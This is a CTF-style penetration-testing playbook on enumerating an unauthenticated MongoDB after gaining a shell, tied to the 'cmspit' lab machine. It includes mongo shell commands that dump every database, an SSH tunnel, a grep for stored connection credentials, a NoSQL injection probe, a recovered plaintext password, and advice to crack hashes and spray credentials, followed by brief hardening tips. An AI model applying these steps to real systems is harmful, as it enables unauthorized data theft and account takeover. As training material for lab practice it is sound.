# MongoDB Enumeration from a Foothold

Used on: **cmspit**

You landed a shell on a box that runs MongoDB locally — it's the storage tier for the web app you just compromised. Mongo's default auth posture is "no auth", and even when an app has hard-coded creds in its config, the localhost client almost never asks for them. List the databases, list the collections, dump the user / config collections, and you usually walk away with a second-stage credential the web app didn't reveal.

## When to Use

- Shell access is gained on a host where `ss -tlnp` or `pgrep` shows `mongod` listening on port `27017`
- The MongoDB instance allows connections without authentication
- App configuration files (`cockpit/config.yaml`, `.env`) reveal MongoDB credentials
- The database contains collections named `users`, `flag`, `secrets`, or `config`

## Prerequisites
- Shell on a host running `mongod` (any uid). Confirm with `ss -tlnp | grep 27017` or `pgrep mongod`.
- `mongo` (legacy 4.x shell) **or** `mongosh` (6.x+) on the box. If neither, scp / curl one in or use `nc 127.0.0.1 27017` against the wire protocol (fiddly — usually faster to install).
- No auth, OR creds you've already harvested (env vars, app config files like `cockpit/config.yaml`, `.env`, `wp-config.php`-style settings).

## How It Works

`mongod` listens on `127.0.0.1:27017` by default. The `mongo` shell speaks the binary wire protocol, returns BSON, and is essentially a JS REPL. Apps that bind their own DB usually ship with `auth=false` "for now" — this never gets switched on.

The two collections worth checking on every CMS / app DB:
1. `users` (or `user`) — names, password hashes, sometimes plain.
2. `flag` / `secrets` / `config` — direct loot, especially in CTFs.
3. `<app>db` / `<app>backup` / `<appname>_old` — stale data the dev forgot to drop.

## Steps

### 1. Connect
<!-- cmd: linux -->
```bash
mongo                   # legacy shell, no args -> 127.0.0.1:27017
mongosh                 # 6.x+ shell, same default
mongo --port 27017
mongo "mongodb://user:pass@127.0.0.1:27017/dbname"   # auth case
```
Used on: **cmspit**

### 2. Map the databases
<!-- cmd: cross-platform -->
```javascript
> show dbs
admin     0.000GB
cockpitdb 0.012GB
config    0.000GB
local     0.000GB
sudousersbak 0.000GB         unusual name, prime suspect
```

### 3. Walk the suspect DB
<!-- cmd: cross-platform -->
```javascript
> use sudousersbak
switched to db sudousersbak
> show collections
flag
system.indexes
user
> db.flag.find()
{ "_id" : ObjectId("..."), "flag" : "..." }     // CTF marker / hint
> db.user.find()
{ "_id" : ObjectId("60a89d0caadffb0ea68915f9"), "name" : "p4ssw0rdhack3d!123" }
{ "_id" : ObjectId("60a89dfbaadffb0ea68915fa"), "name" : "stux" }
```
Used on: **cmspit** -- `stux:p4ssw0rdhack3d!123` -> `su stux`.

### 4. Generic loot queries

<!-- cmd: cross-platform -->
```javascript
// pretty print
> db.user.find().pretty()
// project specific fields
> db.user.find({}, {name:1, password:1, _id:0})
// regex hunt
> db.users.find({ "password": { "$exists": true } })
> db.config.find({}, {_id:0})
// raw count
> db.users.count()

// every collection in every DB (one-shot)
> db.adminCommand("listDatabases").databases.forEach(function(d){
    db = db.getSiblingDB(d.name);
    db.getCollectionNames().forEach(function(c){
      print(d.name + "." + c + ":");
      printjson(db[c].findOne());
    });
  });
```

### 5. Tunnel out (when mongo is bound to localhost)

If mongo isn't reachable from your attacker box but you have an SSH foothold, [SSH local forward](../pivot/ssh-tunneling.md) it:
<!-- cmd: linux -->
```bash
ssh -L 27017:127.0.0.1:27017 user@$TARGET
mongo --host 127.0.0.1 --port 27017
```

Now you can use `mongo-express` / Compass GUI from your attacker side.

## Variants

| Situation | Adjustment |
|-----------|------------|
| Mongo has auth on | dump app config files (`grep -r mongodb /etc /var/www /opt /home`) -- the connection string with creds is almost always there |
| Mongo bound to public IP | `mongo --host $TARGET --port 27017` directly from your attacker box |
| Older Mongo (= 2.x) | unauth, but `db.runCommand({getLog:'global'})` may also leak op data |
| Web app uses NoSQL injection that exposes the same DB | dump from web (`{"$ne": null}` operator probes) without needing local shell |
| `mongo` not installed and can't add it | use Python: `pip install pymongo` then `python3 -c "from pymongo import MongoClient; c=MongoClient(); print(c.list_database_names())"` |

## What to grep for after dumping

- bcrypt hashes -> `john --format=bcrypt`, `hashcat -m 3200`
- API keys / tokens -> stash for the next pivot, often shared between services
- Email + password pairs -> spray against SSH, the web admin, any other service the box exposes

## Defensive Note

- Enable auth (`security.authorization: enabled` in `mongod.conf`).
- Bind to `127.0.0.1` only unless you genuinely need it on the network.
- Don't keep plaintext fields named `password` / `secret` / `flag` in production collections.

## Related
- [ssh-tunneling.md](../pivot/ssh-tunneling.md) -- when mongo is loopback only
- [mongo](../../tools/database/mongo.md) -- the legacy shell
- [linux-enumeration.md](../../playbooks/enumeration/linux.md) -- what to run before mongo to know mongo is even there
- [cockpit-cms-rce.md](../../exploits/web-rce/cockpit-cms-rce.md) -- the cmspit foothold that fed into this enumeration


